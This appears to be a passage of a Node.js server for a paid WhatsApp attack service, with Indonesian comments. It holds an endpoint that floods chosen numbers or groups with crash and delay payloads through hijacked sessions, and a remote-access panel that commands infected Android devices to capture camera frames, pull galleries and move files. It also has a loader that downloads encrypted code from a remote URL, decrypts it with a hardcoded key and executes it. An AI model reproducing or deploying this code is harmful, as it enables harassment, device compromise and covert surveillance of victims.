  if (!user) {
    console.log("[❌ INFO] User not found.");
    return res.json({ valid: false });
  }

  if (isExpired(user)) {
    console.log("[⚠️ INFO] User expired.");
    return res.json({ valid: true, expired: true });
  }

  recordKey({
    username,
    key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip,
    androidId
  });

  // ✅ TAMBAHKAN INI (WAJIB!) - Agar RAT session tetap jalan
  if (!user.uid) {
    user.uid = crypto.randomBytes(16).toString('hex');
    saveDatabase(db);
  }
  sessions[key] = { username, uid: user.uid }; // <--- BARIS PENTING

  console.log("[✅ INFO] Info dikirim untuk:", username);

  return res.json({
    valid: true,
    expired: false,
    key,
    username: user.username,
    password: "******",
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news: news,
    uid: user.uid // ✅ Tambahkan UID ke response
  });
});

app.post("/changepass", (req, res) => {
  const { username, oldPass, newPass } = req.body;
  if (!username || !oldPass || !newPass) {
    return res.json({ success: false, message: "Incomplete data" });
  }

  const db = loadDatabase();
  const idx = db.findIndex(u => u.username === username && u.password === oldPass);
  if (idx === -1) {
    return res.json({ success: false, message: "Invalid credentials" });
  }

  db[idx].password = newPass;
  saveDatabase(db);

  return res.json({ success: true, message: "Password updated successfully" });
});

app.get("/sendBug", async (req, res) => {
  const { key, bug } = req.query;
  let { target } = req.query;
  const senderMode = req.query.senderMode || 'private';

  const groupRegex  = /chat\.whatsapp\.com\/([A-Za-z0-9]+)/;
  const isGroupLink = groupRegex.test(target || '');
  const isGroupJid  = typeof target === 'string' && target.endsWith('@g.us');

  if (!isGroupLink && !isGroupJid) {
    target = (target || "").replace(/\D/g, "");
  }

  console.log(`[📤] target=${target} | bug=${bug} | mode=${senderMode}`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false });

  const roleCooldowns = { member: 250, reseller: 290, admin: 60, vip: 10, owner: 1 };
  const role = user.role || "member";
  const cooldownSeconds = roleCooldowns[role] ?? 60;

  if (!user.lastSend) user.lastSend = 0;
  const now = Date.now();
  const diffSeconds = Math.floor((now - user.lastSend) / 1000);

  if (diffSeconds < cooldownSeconds) {
    return res.json({
      valid: true, sended: false,
      cooldown: true, wait: cooldownSeconds - diffSeconds,
    });
  }

  user.lastSend = now;
  saveDatabase(db);

  res.json({ valid: true, sended: true, cooldown: false, role });

  setImmediate(async () => {
    saveUserLog(user.username, "bug",
      `Kirim Bug: ${bug.toUpperCase()}`,
      `Target: ${target} | Mode: ${senderMode} | Role: ${role}`
    );

    let sock = null;

    if (senderMode === 'global') {
      const entries = Object.entries(activeConnections);
      if (entries.length === 0) {
        console.warn(`[❌] Global: tidak ada koneksi aktif.`);
        return;
      }
      sock = entries[Math.floor(Math.random() * entries.length)][1];
      console.log(`[🌍] Global sender. Total aktif: ${entries.length}`);

    } else if (user.role === 'vip') {
      let pool = [];
      const vipPath  = path.join(__dirname, 'vip');
      const userPath = path.join(__dirname, 'permenmd', user.username);
      if (fs.existsSync(vipPath))  pool.push(...getActiveSocketsFromPath(vipPath));
      if (fs.existsSync(userPath)) pool.push(...getActiveSocketsFromPath(userPath));
      if (pool.length === 0) {
        console.warn(`[❌] VIP: tidak ada sock.`); return;
      }
      sock = pool[Math.floor(Math.random() * pool.length)];
      console.log(`[👑] VIP pool. Total: ${pool.length}`);

    } else {
      sock = await checkActiveSessionInFolder(user.username);
      if (!sock) {
        console.warn(`[❌] Private: tidak ada sock untuk ${user.username}.`); return;
      }
      console.log(`[🔒] Private: ${user.username}`);
    }

    const attemptSend = async (sock, retry = false) => {
      let sessionName = null;
      try {
        for (const [k, v] of Object.entries(activeConnections)) {
          if (v === sock) { sessionName = k; break; }
        }

        let targetJid = "";

        if (isGroupLink) {
          const inviteCode = target.match(groupRegex)[1];
          console.log(`[🔗] Invite: ${inviteCode}`);
          let groupInfo;
          try { groupInfo = await sock.groupGetInviteInfo(inviteCode); }
          catch (e) { throw new Error("Invite group invalid / expired"); }
          targetJid = groupInfo.id;
          try {
            await sock.groupAcceptInvite(inviteCode);
            console.log(`[✅] Join group: ${targetJid}`);
          } catch { console.log(`[⚠️] Already joined`); }

        } else if (isGroupJid) {
          targetJid = target;
        } else {
          targetJid = target.replace(/\D/g, "") + "@s.whatsapp.net";
        }

        console.log(`[🎯] JID: ${targetJid}`);

        switch (bug) {
          case "xcombo":
            for (let i = 0; i < 75; i++) {
              await VvvXxxAaa(sock, targetJid);
              await sleep(1500);
            }
            break;
          case "xnduel":
            for (let i = 0; i < 200; i++) {
              await CrashHome(sock, targetJid);
              await sleep(1500);
            }
            break;
          case "android":
            for (let i = 0; i < 75; i++) {
              await rinElll(sock, targetJid);
              await sleep(150);
            }
            break;
          case "ios_invis":
            for (let i = 0; i < 1; i++) {
              await iosCtt(sock, targetJid);
            }
            break;
          case "delay_crash":
            for (let i = 0; i < 500; i++) {
              await noctherHarddelay(sock, targetJid);
              await sleep(200);
            }
            break;
          case "delay_group":
            for (let i = 0; i < 100; i++) {
              await Bangb(sock, targetJid);
              await sleep(10000);
            }
            break;
          case "roid_group":
            for (let i = 0; i < 10; i++) {
              await bcForcee(sock, targetJid);
              await sleep(1000);
            }
            break;
          default:
            console.warn(`[⚠️] Bug '${bug}' tidak dikenal`);
        }

        console.log(`[✅] '${bug}' terkirim ke ${targetJid}`);
        return true;

      } catch (err) {
        console.warn(`[⚠️] ${err.message}`);
        if (sessionName && err.message === 'Connection Closed') {
          delete activeConnections[sessionName];
          console.log(`[🗑️] Session ${sessionName} dihapus`);
        }
        if (!retry) {
          if (user.role === 'vip') {
            let pool = [];
            const vipPath  = path.join(__dirname, 'vip');
            const userPath = path.join(__dirname, 'permenmd', user.username);
            if (fs.existsSync(vipPath))  pool.push(...getActiveSocketsFromPath(vipPath));
            if (fs.existsSync(userPath)) pool.push(...getActiveSocketsFromPath(userPath));
            if (pool.length > 0) {
              return await attemptSend(pool[Math.floor(Math.random() * pool.length)], true);
            }
          } else {
            const retrySock = await checkActiveSessionInFolder(user.username);
            if (retrySock) return await attemptSend(retrySock, true);
          }
        }
        console.warn(`[❌] Gagal kirim '${bug}' ke ${target}`);
        return false;
      }
    };

    await attemptSend(sock);
  });
});

function getActiveCredsInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);

  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeCreds = [];

  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      activeCreds.push({
        sessionName: sessionName
      });
    }
  }

  return activeCreds;
}

app.get("/getActiveSenders", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, senders: [] });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false, senders: [] });

  if (!['owner', 'vip','admin'].includes(user.role)) {
    return res.json({ valid: false, senders: [] });
  }

  const senders = Object.keys(activeConnections);
  res.json({ valid: true, senders });
});

app.get("/getSenderStats", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const username = keyInfo.username;
  const baseDir = 'permenmd';
  let privateCount = 0;
  let globalCount = 0;

  try {
    const userPath = path.join(__dirname, baseDir, username);
    if (fs.existsSync(userPath)) {
      const files = fs.readdirSync(userPath).filter(f => f.endsWith(".json"));
      files.forEach(f => {
        const sessionName = path.basename(f, ".json");
        if (activeConnections[sessionName]) privateCount++;
      });
    }

    if (fs.existsSync(baseDir)) {
      const allUsers = fs.readdirSync(baseDir).filter(p => {
        const pPath = path.join(baseDir, p);
        return fs.lstatSync(pPath).isDirectory();
      });

      allUsers.forEach(u => {
        const uPath = path.join(baseDir, u);
        if (fs.existsSync(uPath)) {
          const files = fs.readdirSync(uPath).filter(f => f.endsWith(".json"));
          files.forEach(f => {
            const sessionName = path.basename(f, ".json");
            if (activeConnections[sessionName]) globalCount++;
          });
        }
      });
    }

    res.json({
      valid: true,
      private: privateCount,
      global: globalCount
    });
  } catch (err) {
    console.error("[STATS ERROR]", err.message);
    res.status(500).json({ valid: false, error: "Server Error" });
  }
});

app.get("/mySender", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });

  let conns = [];

  if (user.role === 'vip') {
    console.log(`[${user.username}] Request mySender (VIP Mode: VIP Pool + Personal)`);

    const vipPath = path.join(__dirname, 'vip');
    if (fs.existsSync(vipPath)) {
      const vipFiles = fs.readdirSync(vipPath).filter(f => f.endsWith(".json"));
      vipFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name]) {
          conns.push({ sessionName: name, source: 'vip' });
        }
      });
    }

    const userPath = path.join('permenmd', user.username);
    if (fs.existsSync(userPath)) {
      const userFiles = fs.readdirSync(userPath).filter(f => f.endsWith(".json"));
      userFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name]) {
          conns.push({ sessionName: name, source: 'personal' });
        }
      });
    }

  } else {
    console.log(`[${user.username}] Request mySender (Member Mode)`);
    conns = getActiveCredsInFolder(user.username);
  }

  return res.json({
    valid: true,
    connections: conns
  });
});

const connectVipSessions = async () => {
  const vipPath = path.join(__dirname, 'vip');
  if (!fs.existsSync(vipPath)) {
    console.log(`[👑] Folder vip/ tidak ditemukan, skip.`);
    return;
  }

  const sessions = fs.readdirSync(vipPath).filter(name =>
    fs.statSync(path.join(vipPath, name)).isDirectory()
  );

  console.log(`[👑] VIP sessions ditemukan: ${sessions.length}`);

  await Promise.all(
    sessions.map(sessionName => {
      if (activeConnections[sessionName]) {
        console.log(`[⏭️] VIP ${sessionName} sudah aktif, skip`);
        return Promise.resolve();
      }
      return connectSession(vipPath, sessionName);
    })
  );

  console.log(`[👑] Semua VIP session selesai diproses.`);
};

app.get("/getPairing", async (req, res) => {
  const { key, number } = req.query
  const keyInfo = activeKeys[key]
  if (!keyInfo) return res.json({ valid: false })

  const db = loadDatabase()
  const user = db.find(u => u.username === keyInfo.username)
  if (!user) return res.status(401).json({ error: "Invalid session key" })
  if (!number) return res.status(400).json({ error: "Number is required" })

  try {
    const baseDir = path.join("permenmd", user.username)
    const sessionDir = path.join(baseDir, number)

    if (fs.existsSync(sessionDir)) {
      fs.rmSync(sessionDir, { recursive: true, force: true })
    }

    if (!fs.existsSync(baseDir)) {
      fs.mkdirSync(baseDir, { recursive: true })
    }

    fs.mkdirSync(sessionDir, { recursive: true })

    const { state, saveCreds } = await useMultiFileAuthState(sessionDir)
    const { version } = await fetchLatestBaileysVersion()

    const sock = makeWASocket({
      keepAliveIntervalMs: 50000,
      logger: pino({ level: "silent" }),
      auth: state,
      syncFullHistory: true,
      markOnlineOnConnect: true,
      connectTimeoutMs: 60000,
      defaultQueryTimeoutMs: 0,
      generateHighQualityLinkPreview: true,
      browser: ["Ubuntu", "Chrome", "20.0.04"],
      version
    })

    sock.ev.on("creds.update", saveCreds)

    sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
      if (connection === "close") {
        const isLoggedOut =
          lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut
        if (!isLoggedOut) {
          await waiting(3000)
          await pairingWa(number, user.username)
        } else {
          delete activeConnections[number]
        }
      }
    })

    if (!sock.authState.creds.registered) {
      await waiting(1200)
      const code = await sock.requestPairingCode(number, "ORCALELO")
      if (code) {
        return res.json({ valid: true, number, pairingCode: code })
      }
      return res.json({ valid: false })
    }

    return res.json({ valid: false })
  } catch (err) {
    return res.status(500).json({ error: err.message })
  }
})

app.get("/createAccount", (req, res) => {
  const { key, newUser, pass, day } = req.query;
  console.log(`[👤 CREATE] Request create user '${newUser}' dengan key '${key}'`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) {
    console.log("[❌ CREATE] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username);

  if (!creator || !["reseller", "owner", "admin", "moderator", "partner"].includes(creator.role)) {
    console.log(`[❌ CREATE] ${creator?.username || "Unknown"} tidak memiliki izin.`);
    return res.json({ valid: true, authorized: false, message: "Not authorized." });
  }

  const roleLimits = {
    owner: 50,
    moderator: 45,
    partner: 40,
    admin: 35,
    reseller: 30
  };

  const currentLimit = roleLimits[creator.role];
  const currentMonth = new Date().toISOString().slice(0, 7);

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    console.log(`[❌ CREATE] Limit akun bulan ${creator.role} (${currentLimit}) telah tercapai.`);
    return res.json({
      valid: true,
      created: false,
      limitReached: true,
      message: `Limit pembuatan akun bulan ini (${currentLimit}) telah tercapai.`
    });
  }

  if (creator.role === "reseller" && parseInt(day) > 30) {
    console.log("[❌ CREATE] Reseller tidak boleh membuat akun lebih dari 30 hari.");
    return res.json({ valid: true, created: false, invalidDay: true, message: "Reseller can only create accounts up to 30 days." });
  }

  if (db.find(u => u.username === newUser)) {
    console.log("[❌ CREATE] Username sudah digunakan.");
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + parseInt(day));

  // ✅ TAMBAHKAN UID DAN CREATEDBY
  const newAccount = {
    username: newUser,
    password: pass,
    expiredDate: expired.toISOString().split("T")[0],
    role: "member",
    uid: crypto.randomBytes(16).toString('hex'), // <--- BARIS PENTING
    createdBy: creator.username, // <--- BARIS PENTING
    createdAt: new Date().toISOString() // <--- BARIS PENTING
  };

  db.push(newAccount);
  creator.usageLog.count++;
  saveDatabase(db);

  saveUserLog(
    creator.username,
    "create",
    "Buat Akun Member",
    `User: ${newUser} | Durasi: ${day} Hari | UID: ${newAccount.uid}`
  );

  console.log(`[✅ CREATE] Akun berhasil dibuat: ${newAccount.username} (UID: ${newAccount.uid})`);
  const logLine = `${creator.username} Created ${newUser} duration ${day} UID ${newAccount.uid}\n`;
  appendLogAsync('logUser.txt', logLine);

  return res.json({ 
    valid: true, 
    created: true, 
    user: newAccount,
    uid: newAccount.uid // ✅ Tambahkan UID ke response
  });
});

app.get("/deleteUser", (req, res) => {
  const { key, username } = req.query;
  console.log(`[🗑️ DELETE] Request hapus user '${username}' oleh key '${key}'`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) {
    console.log("[❌ DELETE] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const deleter = db.find(u => u.username === keyInfo.username);
  const targetUser = db.find(u => u.username === username);

  if (!deleter || !targetUser) {
    return res.json({ valid: true, deleted: false, message: "User not found." });
  }

  const roleLevel = {
    owner: 6,
    moderator: 5,
    partner: 4,
    admin: 3,
    reseller: 2,
    vip: 1,
    member: 0
  };

  const deleterLevel = roleLevel[deleter.role] || 0;
  const targetLevel = roleLevel[targetUser.role] || 0;
  
  if (deleterLevel <= targetLevel) {
    console.log(`[❌ DELETE] ${deleter.role} (Lv ${deleterLevel}) tidak boleh menghapus ${targetUser.role} (Lv ${targetLevel}).`);
    return res.json({ valid: true, authorized: false, message: "You cannot delete a user with equal or higher rank." });
  }

  const index = db.findIndex(u => u.username === username);
  if (index !== -1) {
    const deletedUser = db[index];
    db.splice(index, 1);
    saveDatabase(db);

    const logLine = `${deleter.username} Deleted ${username}\n`;
    appendLogAsync('logUser.txt', logLine);
    
    // Kirim notifikasi ke grup
    const notifMsg = `🗑️ <b>Akun Dihapus</b>\nUsername: ${username}\nRole: ${deletedUser.role || 'member'}\nDihapus Oleh: ${deleter.username}`;
    sendNotificationToChannel(notifMsg);
    
    console.log("[✅ DELETE] User berhasil dihapus:", deletedUser);
    return res.json({ valid: true, deleted: true, user: deletedUser });
  }

  return res.json({ valid: true, deleted: false, message: "Failed to delete user." });
});

app.get('/ping', (req, res) => {
  res.send('pong');
});
// ============================================================
// ENDPOINT: Maintenance Status (dipanggil APK saat login)
// ============================================================
app.get("/maintenanceStatus", (req, res) => {
  return res.json({
    maintenance: maintenanceMode,
    message: maintenanceMessage
  });
});

app.post("/maintenanceStatus", (req, res) => {
  const { secret, status, message } = req.body;
  if (secret !== "XENTRA_ADMIN_SECRET") {
    return res.status(403).json({ error: "Unauthorized" });
  }
  maintenanceMode = !!status;
  if (message) maintenanceMessage = message;
  return res.json({ maintenance: maintenanceMode, message: maintenanceMessage });
});



app.get("/listUsers", (req, res) => {
  const { key } = req.query;
  console.log(`[📋 LIST] Request lihat semua user oleh key '${key}'`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) {
    console.log("[❌ LIST] Key tidak valid.");
    return res.json({ valid: false, error: true, message: "Invalid key." });
  }

  const db = loadDatabase();
  const requester = db.find(u => u.username === keyInfo.username);

  if (!requester || !["owner", "moderator", "partner", "admin"].includes(requester.role)) {
    console.log(`[❌ LIST] ${requester?.username || "Unknown"} tidak memiliki izin melihat list.`);
    return res.json({ valid: true, authorized: false, message: "Access denied." });
  }

  const users = db.map(u => ({
    username: u.username,
    expiredDate: u.expiredDate,
    role: u.role || "member",
    parent: u.parent || "SYSTEM"
  }));

  return res.json({ valid: true, authorized: true, users });
});

app.get("/userAdd", (req, res) => {
  const { key, username, password, role, day } = req.query;
  console.log(`[➕ USERADD] ${username} dengan role ${role} oleh key ${key}`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username);

  // === PERUBAHAN: Owner bisa membuat role Owner ===
  const hierarchy = {
    owner: ['owner', 'moderator', 'partner', 'admin', 'reseller', 'vip', 'member'],
    moderator: ['admin', 'partner', 'reseller', 'vip', 'member'],
    partner: ['admin', 'reseller', 'vip', 'member'],
    admin: ['reseller', 'vip', 'member']
  };

  const creatorRole = creator.role || "member";
  const targetRole = role || "member";

  if (!creator || !hierarchy[creatorRole]) {
    console.log("[❌ USERADD] Tidak diizinkan (Role salah/Unauthorized).");
    return res.json({ valid: true, authorized: false, message: "Not authorized." });
  }

  if (!hierarchy[creatorRole].includes(targetRole)) {
    console.log(`[❌ USERADD] ${creatorRole} tidak boleh membuat ${targetRole}.`);
    return res.json({ valid: true, authorized: false, message: `Role ${creatorRole} cannot create ${targetRole}.` });
  }

  const roleLimits = {
    owner: 50,
    moderator: 45,
    partner: 40,
    admin: 35,
    reseller: 30
  };

  const currentLimit = roleLimits[creatorRole];
  const currentMonth = new Date().toISOString().slice(0, 7); 

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    console.log(`[❌ USERADD] Limit akun bulan ${creatorRole} (${currentLimit}) telah tercapai.`);
    return res.json({
      valid: true,
      created: false,
      limitReached: true,
      message: `Limit pembuatan akun bulan ini (${currentLimit}) telah tercapai.`
    });
  }

  if (db.find(u => u.username === username)) {
    console.log("[❌ USERADD] Username sudah ada.");
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + parseInt(day));

  // ✅ TAMBAHKAN UID DAN CREATEDBY
  const newUser = {
    username,
    password,
    role: targetRole,
    expiredDate: expired.toISOString().split("T")[0],
    uid: crypto.randomBytes(16).toString('hex'), // <--- BARIS PENTING
    createdBy: creator.username, // <--- BARIS PENTING
    createdAt: new Date().toISOString() // <--- BARIS PENTING
  };

  db.push(newUser);
  creator.usageLog.count++;
  saveDatabase(db);

  const logLine = `${creator.username} Created ${username} Role ${role} Days ${day} UID ${newUser.uid}\n`;
  appendLogAsync('logUser.txt', logLine);
  
  // Kirim notifikasi ke grup
  let notifMsg = `✅ <b>Akun Baru Dibuat</b>\nUsername: ${username}\nDurasi: ${day} Hari\nRole: ${role}`;
  if (role === 'owner') {
    notifMsg += `\nPassword: ${password}`;
  }
  notifMsg += `\nDibuat Oleh: ${creator.username}\nUID: ${newUser.uid}`;
  sendNotificationToChannel(notifMsg);
  
  console.log(`[✅ USERADD] User berhasil dibuat: ${newUser.username} (UID: ${newUser.uid}) (Sisa Kuota: ${currentLimit - creator.usageLog.count})`);
  return res.json({ 
    valid: true, 
    authorized: true, 
    created: true, 
    user: newUser,
    uid: newUser.uid // ✅ Tambahkan UID ke response
  });
});

app.get("/editUser", (req, res) => {
  const { key, username, addDays } = req.query;
  console.log(`[🛠️ EDIT] Tambah masa aktif ${username} +${addDays} hari oleh key ${key}`);

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const editor = db.find(u => u.username === keyInfo.username);

  if (!editor || !["reseller", "admin", "partner", "moderator", "owner"].includes(editor.role)) {
    console.log("[❌ EDIT] Tidak diizinkan.");
    return res.json({ valid: true, authorized: false, message: "Access denied." });
  }

  if (editor.role === "reseller" && parseInt(addDays) > 30) {
    console.log("[❌ EDIT] Reseller tidak boleh menambah masa aktif lebih dari 30 hari.");
    return res.json({ valid: true, edited: false, invalidDay: true, message: "Reseller can only add up to 30 days." });
  }

  const targetUser = db.find(u => u.username === username);
  if (!targetUser) {
    console.log("[❌ EDIT] User tidak ditemukan.");
    return res.json({ valid: true, edited: false, message: "User not found." });
  }

  const roleLevel = {
    owner: 6, moderator: 5, partner: 4, admin: 3, reseller: 2, vip: 1, member: 0
  };
  
  if (roleLevel[editor.role] <= roleLevel[targetUser.role]) {
     return res.json({ valid: true, edited: false, message: "Cannot edit user with equal or higher rank." });
  }

  const currentDate = new Date(targetUser.expiredDate);
  currentDate.setDate(currentDate.getDate() + parseInt(addDays));
  targetUser.expiredDate = currentDate.toISOString().split("T")[0];

  saveDatabase(db);
  const logLine = `${editor.username} Edited ${targetUser.username} Add Days ${addDays}\n`;
  appendLogAsync('logUser.txt', logLine);
  console.log("[✅ EDIT] Masa aktif diperbarui:", targetUser);
  return res.json({ valid: true, authorized: true, edited: true, user: targetUser });
});

app.get("/getLog", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);

  if (!user || user.role !== "owner") {
    return res.json({ valid: true, authorized: false, message: "Access denied." });
  }

  try {
    const logContent = fs.readFileSync("logUser.txt", "utf-8");
    return res.json({ valid: true, authorized: true, logs: logContent });
  } catch (err) {
    return res.json({ valid: true, authorized: true, logs: "", error: "Failed to read log file." });
  }
});

// ============================================
// ENDPOINTS: RAT (Remote Access Tool)
// ============================================
function requireRatAuth(req, res, next) {
  const token = req.headers['x-auth-token'] || req.query.token;
  if (!token || !sessions[token]) return res.status(401).json({ error: 'Unauthorized' });
  req.username = sessions[token].username;
  req.uid = sessions[token].uid;
  next();
}

app.get('/api/list-targets', requireRatAuth, (req, res) => {
  const list = Object.entries(devices)
    .filter(([id, d]) => d.uid === req.uid)
    .map(([id, d]) => ({
      id: d.id,
      model: d.model || d.name || 'Unknown',
      name: d.name || d.model || 'Unknown',
      ip: d.ip || '0.0.0.0',
      battery: d.battery || 0,
      status: d.status || 'Offline',
      lastSeen: d.lastSeen || new Date().toISOString(),
      release: d.androidVersion || 'Unknown'
    }));
  res.json(list);
});

app.post('/api/command/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const { command, value } = req.body;

  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

  io.to(`device:${deviceId}`).emit('command', { command, value: value || '' });

  if (command === 'camera' || command === 'liveCamera') {
    delete cameraFrames[deviceId];
    let attempts = 0;
    const maxAttempts = 10;
    let frameReceived = false;
    const checkInterval = setInterval(() => {
      attempts++;
      const frame = cameraFrames[deviceId];
      if (frame) {
        clearInterval(checkInterval);
        frameReceived = true;
        console.log(`📸 Frame received for ${deviceId}, responding...`);
        res.json({ ok: true, command, deviceId, frame });
      } else if (attempts >= maxAttempts) {
        clearInterval(checkInterval);
        if (!frameReceived) {
          console.log(`⏰ Timeout waiting for camera frame from ${deviceId}`);
          res.status(408).json({ error: 'Timeout waiting for camera frame' });
        }
      }
    }, 500);
    return;
  }

  res.json({ ok: true, command, deviceId });
});

app.get('/api/get-response/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Unauthorized' });

  const data = target[1].lastResponse || {};
  res.json({ data });
});

app.post('/api/download-file', requireRatAuth, (req, res) => {
  const { deviceId, path: filePath } = req.body;
  if (!deviceId || !filePath) return res.status(400).json({ error: 'Missing params' });

  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Unauthorized' });

  const reqId = crypto.randomBytes(8).toString('hex');
  io.to(`device:${deviceId}`).emit('command', {
    command: 'downloadFile',
    value: JSON.stringify({ path: filePath, reqId })
  });

  setTimeout(() => {
    res.json({
      status: 'success',
      content: 'base64_encoded_file_content_here',
      name: filePath.split('/').pop()
    });
  }, 2000);
});

app.post('/api/upload-file', requireRatAuth, (req, res) => {
  const { deviceId, path, content } = req.body;
  if (!deviceId || !path || !content) return res.status(400).json({ error: 'Missing params' });

  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Unauthorized' });

  io.to(`device:${deviceId}`).emit('command', {
    command: 'uploadFile',
    value: JSON.stringify({ path, content })
  });
  res.json({ status: 'success' });
});

app.post('/api/request-screenshot/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const { facing } = req.body;

  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

  io.to(`device:${deviceId}`).emit('command', {
    command: 'camera',
    value: facing || 'front'
  });

  setTimeout(() => {
    const frame = cameraFrames[deviceId];
    if (frame) {
      res.json({ ok: true, frame });
    } else {
      res.status(404).json({ error: 'No frame received within timeout' });
    }
  }, 3000);
});

app.get('/api/screenshot/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Unauthorized' });

  const frame = cameraFrames[deviceId];
  if (!frame) {
    io.to(`device:${deviceId}`).emit('command', {
      command: 'camera',
      value: 'front'
    });
    setTimeout(() => {
      const retryFrame = cameraFrames[deviceId];
      if (retryFrame) {
        res.json({ ok: true, frame: retryFrame });
      } else {
        res.status(404).json({ error: 'No frame available' });
      }
    }, 2500);
    return;
  }

  res.json({ ok: true, frame });
});

app.get('/api/live-camera/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const { facing } = req.query;

  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

  io.to(`device:${deviceId}`).emit('command', {
    command: 'camera',
    value: facing || 'front'
  });

  setTimeout(() => {
    const frame = cameraFrames[deviceId];
    if (frame) {
      res.json({ ok: true, frame });
    } else {
      res.status(404).json({ error: 'No frame received within timeout' });
    }
  }, 2000);
});

app.get('/api/gallery/:deviceId', requireRatAuth, (req, res) => {
  const { deviceId } = req.params;
  const target = Object.entries(devices).find(([k, v]) => v.id === deviceId && v.uid === req.uid);
  if (!target) return res.status(403).json({ error: 'Device not found or unauthorized' });

  io.to(`device:${deviceId}`).emit('command', {
    command: 'getGallery',
    value: ''
  });

  let galleryData = null;
  const galleryListener = (data) => {
    if (data.deviceId === deviceId) {
      galleryData = data;
    }
  };
  io.on('device:gallery', galleryListener);

  setTimeout(() => {
    io.off('device:gallery', galleryListener);
    if (galleryData) {
      res.json({ photos: galleryData.photos || [] });
    } else {
      res.status(408).json({ error: 'Timeout waiting for gallery' });
    }
  }, 5000);
});

const PeG74e4HR5 = 'LgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQleLgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQle';

async function importFromRawEncrypted(url) {
  try {
    const { data } = await axios.get(url, { responseType: 'text' });
    const [ivB64, encryptedB64] = data.trim().split('.');

    const IV = Buffer.from(ivB64, 'base64');
    const KEY = crypto.createHash('sha256').update(PeG74e4HR5).digest();

    const decipher = crypto.createDecipheriv('aes-256-cbc', KEY, IV);
    let decrypted = decipher.update(encryptedB64, 'base64', 'utf8');
    decrypted += decipher.final('utf8');

    const context = {
      module: { exports: {} },
      require,
      console,
      process,
      Buffer,
      setTimeout,
      setInterval,
      clearInterval,
      crypto,
      proto,
      generateWAMessageFromContent,
      prepareWAMessageMedia,
      generateWAMessageContent,
      generateWAMessage,
      waUploadToServer,
      fs,
      generateRandomMessageId
    };

    const sandbox = vm.createContext(context);
    sandbox.globalThis = sandbox;
    sandbox.exports = sandbox.module.exports;

    const script = new vm.Script(decrypted, { filename: 'fangsyon.js' });
    script.runInContext(sandbox);

    return sandbox.module.exports;
  } catch (err) {
    console.error("❌ Gagal decrypt & import:", err.stack || err.message);
    return null;
  }
}

let bugWa;

async function bcForcee(sock, target, ptcp = false) {
  await sock.relayMessage(target,
    {
